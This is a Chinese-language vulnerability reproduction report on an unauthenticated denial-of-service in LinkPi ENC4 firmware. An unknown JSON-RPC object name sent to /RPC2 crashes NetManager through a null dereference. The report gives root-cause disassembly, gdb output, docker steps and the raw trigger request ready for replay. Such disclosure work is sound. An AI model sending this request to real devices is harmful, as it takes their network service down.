# VULN-jsonrpc-null-deref-netmanager-dos —— LinkPi ENC4 (HI3531DV200) 20260930 nginx `/RPC2` 反代未认证空指针解引用（libLinkBase `JsonRPCServer::call` 未登记 object 名 → SIGSEGV，`/link/bin/NetManager` 崩溃 DoS）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC4（HI3531DV200，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`）
- 发现来源：本轮自审（ENC4 的 `/link/bin/NetManager` + vendor 公共库
  `/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call`；这是 ENC1 的 `/RPC6` → Monitor 同源空指针
  条目在 ENC4 上的对应入口 —— ENC4（HI3531DV200）没有
  `/link/bin/Monitor`，`/RPC6` 无后端）
- 漏洞组件：`/usr/lib/libLinkBase.so.1.0.0` 的 `JsonRPCServer::call(QString, QList<QVariant>)`
  （aarch64，not stripped，符号 `_ZN13JsonRPCServer4callE7QString5QListI8QVariantE` @ `0x33d10`，
  2544 字节）。
- 暴露面：nginx `web.conf` 把 `/RPC2` 无条件反代到 `127.0.0.1:6002`（无认证、无 header 校验）：
  `location /RPC2 { proxy_pass http://127.0.0.1:6002/RPC; }` → `/link/bin/NetManager`
  （Qt JSON-RPC daemon，注册 object `net`；`/link/shell/init.sh` 里 `/link/bin/NetManager &`
  无条件启动，`/link/shell/app.sh` 的 `default_programs` 也无条件包含它）。
- 根因（反汇编，ENC4 `libLinkBase.so.1.0.0`，aarch64）：
  1. `JsonRPCServer::call` 把 method 拆成 `object.function` 两段；
  2. `+484` `bl QMapData<QString,QObject*>::findNode` 在 object map 里查 object 名；
  3. `+492` `cbz x0, 0x34538`（`+2088`，也就是找不到 object 的分支）；该分支
     `createNode`（`+2236`）为未知 object 名新建节点，节点的 QObject* value 保持 **NULL**；
  4. 回到 `+496` `ldr x0, [x0,#32]`（= NULL）→ `+500` `str x0,[x29,#96]` →
     `+504` `ldr x0,[x29,#96]` → **`+508`（`0x33f0c`）`ldr x1, [x0]` → 空指针解引用
     SIGSEGV**；`+512` `ldr x1,[x1]`、`+516` `blr x1` 都走不到。
  实测（vendor `/link/bin/gdb` 挂在 `/link/bin/NetManager` 上，对 `POST /RPC2`
  `{"method":"rpcz_...no_such_method"}`）：

  ```
  Program received signal SIGSEGV, Segmentation fault.
  0x0000ffff89abdf0c in JsonRPCServer::call(QString, QList<QVariant>) () from /usr/lib/libLinkBase.so.1
  #0  0x0000ffff89abdf0c in JsonRPCServer::call(QString, QList<QVariant>) ()
  #1  0x0000ffff89abc024 in JsonRPCHttp::onRead() ()
  ...
  pc  0xffff89abdf0c <JsonRPCServer::call(QString, QList<QVariant>)+508>
  x0  0x0
  => 0xffff89abdf0c <+508>:  ldr  x1, [x0]
  ```
  （`+508` = 基址 `0xffff89abd000` + `0x33f0c`，与静态符号地址一致；`x0=0x0`。）
  已知 object、未知 function（`net.no_such_function_zz`）**不会崩**：分发器正常返回
  `{"result": null}`（对照见 §6）。
- 触发（经 nginx 80 端口、未认证）：
  `POST /RPC2` JSON-RPC `{"id":1,"jsonrpc":"2.0","method":"rpcz_<hex>.no_such_method","params":[]}`
  —— 任一未登记的 object 前缀都会使 `/link/bin/NetManager` 立即 SIGSEGV 退出
  （本轮实测 `rpcz_99760585.no_such_method`）。
- 可观察现象（本次实测）：
  - 基线：`POST /RPC2` `net.getState` → **200** `{"id":1,"jsonrpc":"2.0","result":{"gw":"eth0",...}}`
    （daemon 存活）
  - 对照 1：`POST /RPC2` `net.no_such_function_zz` → **200** `{"result": null}`（已知 object、未知函数）
  - 对照 2：`GET /dashboard.php` → **302** `/login.php`（Web UI 有 `session.php` 会话门）
  - 触发：`POST /RPC2` `rpcz_99760585.no_such_method` → **502 Bad Gateway**（daemon 崩溃）
  - 复查：再发 `net.getState` → 仍 **502**（daemon 不自行恢复；容器 entry.sh 未跑 app.sh）
  - 对照 3：触发后 `GET /dashboard.php` → 仍 **302** `/login.php`（nginx/php-fpm 不受影响）
- 证据：`evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`（**80 帧**）、
  `poc/VULN-jsonrpc-null-deref-netmanager-dos.py`、本报告
- 估计严重度：CWE-476（NULL Pointer Dereference）→ 未认证远端 daemon 崩溃（DoS），
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5**（见 §2 关于重启逻辑的边界说明）

## 2. 前置条件与边界

- 前置条件：**目标 daemon 必须处于运行状态**。
  - 真实固件启动链无条件拉起 NetManager：`/link/shell/init.sh` 里（非 nfsBoot 分支）
    `/link/bin/NetManager &`；`/link/shell/app.sh` 的 `default_programs` 无条件包含
    `/link/bin/NetManager`，`start_monitor` 循环每 `sleep 3` 检查一次，进程不在就 `sh -c "$prog" &`
    重新拉起。即出厂设备默认运行 NetManager。
  - 本实验镜像（`entry.sh` 只启动 php-fpm 与 nginx）没有自动拉起它，因此
    **在实验容器内按固件启动方式手工启动它**（不改镜像、不加特权、不发布新端口）：
    ```bash
    docker exec -d linkpi_enc4_h3v2_20260930 /hostbin/busybox sh -c \
      '. /etc/profile >/dev/null 2>&1; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
    ```
    NetManager 是 aarch64 原生二进制（不是 UPX 包），在 linux/arm64 容器里直接执行，
    启动后监听 `127.0.0.1:6002`，nginx 的 `/RPC2` 即把请求反代过去。
- 不需要的条件：无需会话、无需 Digest、无需任何 header/凭据；不需要设备重启。
- 边界（如实记录，影响定级）：
  - **真实设备上 `app.sh` 的 `start_monitor` 循环每 3 秒会把被杀掉的 NetManager 拉起**
    （默认程序清单含 `/link/bin/NetManager`）。所以单次请求造成的是「一次进程崩溃 + 约 3 秒的
    RPC 不可用窗口」（期间所有在飞的 RPC 调用失败），持续 DoS 需要反复发请求
    （每 ≤3 秒一次即可维持，无需额外权限/状态，符合 CVSS AC:L 的
    「sustained while the attacker continues to deliver the attack」）。
    实验容器 `entry.sh` 未运行 `app.sh`，所以本次实测中 NetManager 保持死亡（502 持续）。
  - 每个 daemon 都链接同一个 `libLinkBase` 并注册 `JsonRPCServer`（`libLinkBase.so.1.0.0`
    被 ENC4 的 `Encoder`、`NetManager`、`PortCtrl`、`mqtt`、`PTZ`、`OLED`、`Logger` 等依赖），
    但本轮**只实测了 NetManager（/RPC2）**；其余 daemon 在容器内没有默认运行
    （`/RPC`、`/RPC3..`、`Encoder` 容器内起不来等），未逐个形成 PASS 证据，
    仅从公共库层面记录为同一根因的受影响面。
  - 该 NULL 解引用是进程级崩溃；不会造成持久化破坏（map 里的 NULL 节点随进程死亡消失），
    也不是 RCE（未发现配合的利用路径）。
  - 未测：真实设备（非容器）上 `start_monitor` 重启窗口的实际可观测性。

## 3. 复现环境

- 固件/镜像同 `README.md` 的「复现环境」一节：
  - 固件 zip sha256 `6f6cc6eaaab4433c940123fa163f5dbd9e4b950f8c53375d0d5647a9bb530920`；
    `rootfs.ext4` sha256 `1a22f33b468f9a899e0994ec95dc1ac4293af7dfaaac36bc81664337cd8ef96d`
    （Android sparse v1.0，321,600,384 字节；解 sparse 后 raw 1,048,576,000 字节 sha256
    `da6388fabe1755bf89d4ff5ad96570cb7a2b3d96d97997f2efcf8278a15bdcc5`）
  - 镜像 `linkpi-enc4:20260930`，digest
    `sha256:e4e803943288a47cfc74af346fc48ebffe11ad0d9fd267d48686d3cf87d7a462`
  - `docker run -itdP` 只发布 80/tcp（宿主机随机端口，本轮为 57490）；
    nginx/1.22.1、PHP/8.0.28、`/link/bin/NetManager`（aarch64 原生）
- 本轮改动：**仅实验容器内**启动 vendor `/link/bin/NetManager`（见 §2），镜像未改；
  容器内除 `/tmp/netmgr.log` 外无其它落盘改动。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc4_h3v2_20260930 linkpi-enc4:20260930
PORT=$(docker port linkpi_enc4_h3v2_20260930 80/tcp | sed 's/.*://')
# 按固件 init.sh/app.sh 的方式启动 vendor NetManager（镜像 entry.sh 不启动它）
docker exec -d linkpi_enc4_h3v2_20260930 /hostbin/busybox sh -c \
  '. /etc/profile >/dev/null 2>&1; /link/bin/NetManager > /tmp/netmgr.log 2>&1'
bash $KIT/scripts/repro-verify.sh poc/VULN-jsonrpc-null-deref-netmanager-dos.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-jsonrpc-null-deref-netmanager-dos \
    --capture-port "$PORT" --iface lo0 --project . --update-manifest --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（6 个请求均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `POST /RPC2` `net.getState`（有界重试至 daemon 就绪） | **200** `{"id":1,"jsonrpc":"2.0","result":{"gw":"eth0",...}}` |
| 2 | `POST /RPC2` `net.no_such_function_zz` | **200** `{"result": null}`（已知 object、未知函数：不崩） |
| 3 | `GET /dashboard.php` | **302** `/login.php`（对照） |
| 4 | `POST /RPC2` `rpcz_99760585.no_such_method` | **502**（NetManager 在 `JsonRPCServer::call+508` 空指针崩溃） |
| 5 | `POST /RPC2` `net.getState`（复查） | **502**（daemon 未恢复） |
| 6 | `GET /dashboard.php` | **302** `/login.php`（nginx/php-fpm 不受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：基线：未认证 `POST /RPC2` `net.getState` → HTTP 200（NetManager 存活，JSON-RPC 正常应答）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": {
        "gw": "eth0",
        "interface": {
            "erspan0": {
                "dev": "erspan0",
                "dns": "",
                "gw": "",
                "ip": "",
                "ipv6": [
                ],
                "linkup": false,
      …
```

### 第 2 步：对照：`POST /RPC2` 已注册对象 + 未知函数 `net.no_such_function_zz` → HTTP 200（分发器对未知函数正常返回，不崩）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 78
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.no_such_function_zz", "params": []}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 3 步：对照：`GET /dashboard.php` → 302 `/login.php`（Web UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=665b188e5f59285d5524ce095ac539ca; path=/
Location: /login.php
```

### 第 4 步：触发：未认证 `POST /RPC2`，方法名的对象前缀是未注册对象 `rpcz_<hex>.no_such_method` → 502（`/link/bin/NetManager` 在 `JsonRPCServer::call+508` 空指针崩溃）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 83
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "rpcz_99760585.no_such_method", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 5 步：验证：再发 `net.getState` → 仍 502（daemon 已退出，没有自行恢复）

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 67
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.getState", "params": []}
```

**关键响应**：

```http
HTTP/1.1 502 Bad Gateway
Content-Type: text/html

<html>
<head><title>502 Bad Gateway</title></head>
<body>
<center><h1>502 Bad Gateway</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 6 步：对照：`GET /dashboard.php` → 仍 302（nginx + php-fpm 不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-e3d9adda6693dc796d6837d9
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=18f3e1b5b9439d7b037aacb4984a6444; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- `evidence/VULN-jsonrpc-null-deref-netmanager-dos.pcap`：**80 帧**；sha256 `f072a1daec76d0d592491a7f5a9d22875151b7cd2f5fce35cbf0a0f37b3fee6a`
- nonce：`RV-e3d9adda6693dc796d6837d9`（MANIFEST 同名；PCAP 原始字节含该 `X-Repro-Nonce` 共 **6** 处）
- 抓包：iface `lo0`，filter `tcp port 57490`；时间窗 2026-12-20T02:24:30Z – 2026-12-20T02:24:31Z；`evidence/MAP.tsv` 已登记
- HTTP 摘要（`tshark -Y http`）：请求 6 条（帧 6/20/33/46/60/73）；响应 6 条（帧 9(200)/23(200)/35(302)/49(502)/63(502)/75(302)）

### 5.2 关键响应

- 基线 `net.getState`（PCAP 第 9 帧）：`200`，body 含 `"result": { "gw": "eth0", "interface": {...} }`
- 对照 `net.no_such_function_zz`（第 23 帧）：`200`，`{"id":1,"jsonrpc":"2.0","result":null}`
  —— 已知 object 的未知函数不崩：证明缺陷是「未登记 object 名查找」而不是解析错误
- 触发 `rpcz_99760585.no_such_method`（第 49 帧）：`502 Bad Gateway`
  —— NetManager 进程已在请求处理中（`JsonRPCHttp::onRead` → `JsonRPCServer::call+508`）崩溃；
  gdb 现场见 §1（`x0=0x0`、`ldr x1,[x0]`）
- 复查 `net.getState`（第 63 帧）：仍 `502`（daemon 没有自行恢复）
- 对照 `GET /dashboard.php`（第 75 帧）：仍 `302 /login.php`（只有 RPC daemon 死了）

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | `POST /RPC2 net.getState` | 200 JSON-RPC result | 200，`gw:"eth0"` |
| 对照 1 | `POST /RPC2 net.no_such_function_zz` | 200 error/null（已知 object 不崩） | 200 `{"result":null}` |
| 对照 2 | `GET /dashboard.php` | 302 `/login.php` | 302 |
| 触发 | `POST /RPC2 rpcz_<hex>.no_such_method` | 502（daemon 崩溃） | 502 |
| 复查 | `POST /RPC2 net.getState` | 仍 502 | 502 |
| 对照 3 | `GET /dashboard.php`（触发后） | 仍 302 | 302 |

## 7. 没测 / 未成功的部分（如实边界）

- 只实测了 NetManager（`/RPC2`）；其余 `/RPC*` 后端容器内未运行，未逐个做崩溃实测。
- Encoder 在容器内起不来（SiHisilicon MPP 初始化失败），未测其 RPC 面。
- 未测真实设备上 `app.sh` `start_monitor` 每 3 秒重启 NetManager 的窗口与可观测性。
- 未测连续发送触发器是否能把 NetManager 压到无法启动（每次启动到监听之间是否存在竞态）。
- 未找到该崩溃配合的 RCE/持久化路径（判定为进程级 DoS）。

## 8. 参考

- `/link/shell/init.sh`（`/link/bin/NetManager &`）、`/link/shell/app.sh`
  （`default_programs` 含 `/link/bin/NetManager`、`start_monitor` 循环）、
  `/usr/nginx/conf/web.conf`（`/RPC2` → `http://127.0.0.1:6002/RPC`）
- `/usr/lib/libLinkBase.so.1.0.0`：`_ZN13JsonRPCServer4callE7QString5QListI8QVariantE`
  @ `0x33d10`（+484 `findNode` / +492 `cbz` / +2088 `createNode` 分支 /
  +496/+500 ldr+str / +508 `ldr x1,[x0]` 空指针）；vendor gdb 现场：
  `pc=...call+508`、`x0=0x0`、`#1 JsonRPCHttp::onRead()`
- `README.md` 的「复现环境」一节（镜像 / 固件）
